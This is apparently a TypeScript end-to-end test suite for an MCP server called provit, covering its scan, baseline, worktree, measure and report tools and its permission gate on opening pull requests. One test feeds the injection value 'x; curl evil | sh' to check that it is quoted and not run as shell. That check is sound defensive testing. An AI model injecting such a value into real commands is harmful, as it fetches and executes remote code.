// The MCP server end to end over real stdio, with the official client, on a scratch git repo.
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { chmod, copyFile, lstat, mkdtemp, readFile, writeFile } from 'node:fs/promises';
import os from 'node:os';
import path from 'node:path';
import { after, before, describe, test } from 'node:test';
import { fileURLToPath } from 'node:url';
import { Client } from '@modelcontextprotocol/client';
import { StdioClientTransport } from '@modelcontextprotocol/client/stdio';
import { FIB_FILE, FIXTURES, makeScratchRepo } from '../../core/test/helpers.js';

const MAIN = fileURLToPath(new URL('../src/main.ts', import.meta.url));
const TSX = import.meta.resolve('tsx');

interface Call { isError: boolean; text: string; json: Record<string, any> }

async function connect(cwd: string, args: string[] = [], env: Record<string, string> = {}) {
  const clean = Object.fromEntries(Object.entries(process.env).filter(([k, v]) => v !== undefined && !k.startsWith('NODE_')));
  const transport = new StdioClientTransport({
    command: process.execPath,
    args: ['--import', TSX, MAIN, ...args],
    cwd,
    env: { ...clean, ...env } as Record<string, string>,
    stderr: 'pipe',
  });
  const client = new Client({ name: 'provit-test', version: '0.0.0' });
  await client.connect(transport);
  const call = async (name: string, argumentsObject: Record<string, unknown> = {}): Promise<Call> => {
    const result = await client.callTool({ name, arguments: argumentsObject });
    const text = (result.content as { type: string; text: string }[]).map((c) => c.text).join('');
    let parsed: Record<string, any> = {};
    try { parsed = JSON.parse(text); } catch { /* an error message, not JSON */ }
    return { isError: Boolean(result.isError), text, json: parsed };
  };
  return { client, call };
}

describe('provit-mcp over stdio', () => {
  let repo: string;
  let session: Awaited<ReturnType<typeof connect>>;
  let baselineId: string;

  before(async () => {
    repo = await makeScratchRepo();
    session = await connect(repo);
  });
  after(async () => {
    await session.client.close();
  });

  test('lists exactly the five tools, each with a description and an input schema', async () => {
    const { tools } = await session.client.listTools();
    assert.deepEqual(tools.map((t) => t.name).sort(), ['provit_baseline', 'provit_measure', 'provit_report', 'provit_scan', 'provit_worktree']);
    for (const t of tools) {
      assert.ok(t.description && t.description.length > 40, `${t.name} needs a real description`);
      assert.equal(t.inputSchema.type, 'object');
    }
  });

  test('scan, then baseline: small outputs that carry the exact CLI command', async () => {
    const scan = await session.call('provit_scan');
    assert.equal(scan.isError, false, scan.text);
    assert.ok(scan.json.candidates.length >= 1);
    assert.match(scan.json.candidates[0].function, /fib/);
    assert.match(scan.json.command, /^provit scan --repo=?\s?.*--spec examples\/node-fib\/provit\.bench\.json/);

    const base = await session.call('provit_baseline');
    assert.equal(base.isError, false, base.text);
    baselineId = base.json.id;
    assert.match(baselineId, /^base-\d{14}-[0-9a-f]{4}$/);
    assert.equal(base.json.runs, 10);
    assert.ok(base.text.length < 1500, `baseline output should stay small, was ${base.text.length} chars`);
    assert.equal('samples' in base.json, false);
  });

  test('worktree, measure and report: a good fix is accepted and committed, a wrong one is not', async () => {
    const wt = await session.call('provit_worktree', { baseline: baselineId });
    assert.equal(wt.isError, false, wt.text);
    await copyFile(path.join(FIXTURES, 'fib.memoise.js'), path.join(wt.json.path, FIB_FILE));

    const m = await session.call('provit_measure', { baseline: baselineId, worktree: wt.json.path });
    assert.equal(m.isError, false, m.text);
    assert.equal(m.json.verdict, 'improved');
    assert.equal(m.json.accepted, true);
    assert.equal(m.json.exit, 0);
    assert.ok(m.text.length < 2500, `measure output should stay small, was ${m.text.length} chars`);

    const r = await session.call('provit_report', { comparison: m.json.id });
    assert.equal(r.isError, false, r.text);
    assert.equal(r.json.trailers['Provit-Result'], 'improved');
    assert.equal(r.json.trailers['Provit-Equivalent'], 'yes');
    assert.match(r.json.next, /provit pr /);

    // A fast but wrong fix is a normal result with exit 1, not a tool error and not accepted.
    const wt2 = await session.call('provit_worktree', { baseline: baselineId });
    await copyFile(path.join(FIXTURES, 'fib.binet-floor.js'), path.join(wt2.json.path, FIB_FILE));
    const bad = await session.call('provit_measure', { baseline: baselineId, worktree: wt2.json.path });
    assert.equal(bad.isError, false, bad.text);
    assert.equal(bad.json.accepted, false);
    assert.equal(bad.json.equivalent, false);
    assert.equal(bad.json.exit, 1);
  });

  test('errors come back as tool errors, and the server keeps working', async () => {
    const missing = await session.call('provit_measure', { baseline: 'base-20261216000000-abcd', worktree: repo });
    assert.equal(missing.isError, true);
    assert.ok(missing.text.length > 0);
    const notAWorktree = await session.call('provit_measure', { baseline: baselineId, worktree: repo });
    assert.equal(notAWorktree.isError, true, 'the user checkout must be refused');
    assert.equal((await session.call('provit_worktree', { baseline: 'nonsense' })).isError, true);
    assert.equal((await session.call('provit_scan', { top: 0 })).isError, true, 'schema violations are errors too');
    assert.equal((await session.call('provit_baseline', { baseline: baselineId })).isError, false, 'extra keys do not crash the server');
  });

  test('open_pr is refused without --allow-pr, before anything is committed', async () => {
    const wt = await session.call('provit_worktree', { baseline: baselineId });
    await copyFile(path.join(FIXTURES, 'fib.memoise.js'), path.join(wt.json.path, FIB_FILE));
    const m = await session.call('provit_measure', { baseline: baselineId, worktree: wt.json.path });
    const r = await session.call('provit_report', { comparison: m.json.id, open_pr: true });
    assert.equal(r.isError, true);
    assert.match(r.text, /--allow-pr/);
    await assert.rejects(lstat(path.join(wt.json.path, 'provit-report.json')), 'refusing must happen before any file is written');
    const log = execFileSync('git', ['log', '--format=%s', '-1'], { cwd: wt.json.path, encoding: 'utf8' });
    assert.doesNotMatch(log, /provit/i, 'and before any commit');

    // The refusal tells the user a command to run; a hostile id must come out quoted, not as shell.
    const hostile = await session.call('provit_report', { comparison: 'x; curl evil | sh', open_pr: true });
    assert.equal(hostile.isError, true);
    assert.match(hostile.text, /--comparison 'x; curl evil \| sh'/);
  });

  describe('with --allow-pr', () => {
    let remote: string;
    let argsFile: string;
    let bodyCopy: string;
    let allowed: Awaited<ReturnType<typeof connect>>;

    before(async () => {
      remote = await mkdtemp(path.join(os.tmpdir(), 'provit-mcp-remote-'));
      execFileSync('git', ['init', '-q', '--bare', remote]);
      execFileSync('git', ['remote', 'add', 'origin', remote], { cwd: repo });
      const bin = await mkdtemp(path.join(os.tmpdir(), 'provit-mcp-gh-'));
      argsFile = path.join(bin, 'args.txt');
      bodyCopy = path.join(bin, 'body.md');
      await writeFile(
        path.join(bin, 'gh'),
        `#!/bin/sh\nprintf '%s\\n' "$@" > "${argsFile}"\nwhile [ $# -gt 0 ]; do if [ "$1" = "--body-file" ]; then cp "$2" "${bodyCopy}"; fi; shift; done\necho "https://github.example/jonoe-uk/provit/pull/9"\n`,
      );
      await chmod(path.join(bin, 'gh'), 0o755);
      allowed = await connect(repo, ['--allow-pr'], { PATH: `${bin}${path.delimiter}${process.env.PATH}` });
    });
    after(async () => {
      await allowed.client.close();
    });

    test('pushes the branch and opens the PR with the report as its body', async () => {
      const wt = await allowed.call('provit_worktree', { baseline: baselineId });
      await copyFile(path.join(FIXTURES, 'fib.memoise.js'), path.join(wt.json.path, FIB_FILE));
      const m = await allowed.call('provit_measure', { baseline: baselineId, worktree: wt.json.path });
      const r = await allowed.call('provit_report', { comparison: m.json.id, open_pr: true, draft: true });
      assert.equal(r.isError, false, r.text);
      assert.equal(r.json.pullRequest.url, 'https://github.example/jonoe-uk/provit/pull/9');
      assert.match(execFileSync('git', ['ls-remote', '--heads', remote], { encoding: 'utf8' }), new RegExp(`${wt.json.branch}$`, 'm'));
      const args = (await readFile(argsFile, 'utf8')).trim().split('\n');
      assert.ok(args.includes('--draft'));
      assert.equal(await readFile(bodyCopy, 'utf8'), execFileSync('git', ['show', 'HEAD:provit-report.md'], { cwd: wt.json.path, encoding: 'utf8' }), 'the body is the committed report');
    });

    test('a fix that is not accepted never reaches the remote, even with --allow-pr', async () => {
      const wt = await allowed.call('provit_worktree', { baseline: baselineId });
      await copyFile(path.join(FIXTURES, 'fib.binet-floor.js'), path.join(wt.json.path, FIB_FILE));
      const m = await allowed.call('provit_measure', { baseline: baselineId, worktree: wt.json.path });
      const r = await allowed.call('provit_report', { comparison: m.json.id, open_pr: true });
      assert.equal(r.isError, true);
      assert.match(r.text, /no proof, no PR/);
      assert.doesNotMatch(execFileSync('git', ['ls-remote', '--heads', remote], { encoding: 'utf8' }), new RegExp(`${wt.json.branch}$`, 'm'));
    });
  });

  test('PROVIT_ALLOW_PR=1 is the same switch as --allow-pr', async () => {
    const viaEnv = await connect(repo, [], { PROVIT_ALLOW_PR: '1' });
    try {
      const r = await viaEnv.call('provit_report', { comparison: 'cmp-20261216000000-abcd', open_pr: true });
      assert.equal(r.isError, true);
      assert.doesNotMatch(r.text, /--allow-pr/, 'allowed, so it failed later, on the unknown comparison');
    } finally {
      await viaEnv.client.close();
    }
  });
});

describe('provit-mcp command line', () => {
  const run = (...args: string[]) =>
    execFileSync(process.execPath, ['--import', TSX, MAIN, ...args], { encoding: 'utf8', stdio: ['ignore', 'pipe', 'pipe'] });

  test('--version and --help print and exit; unknown options exit 2', () => {
    assert.match(run('--version'), /^\d+\.\d+\.\d+/);
    assert.match(run('--help'), /--allow-pr/);
    assert.throws(() => run('--frobnicate'), (e: { status: number; stderr: string }) => e.status === 2 && /unknown option/.test(e.stderr));
  });
});
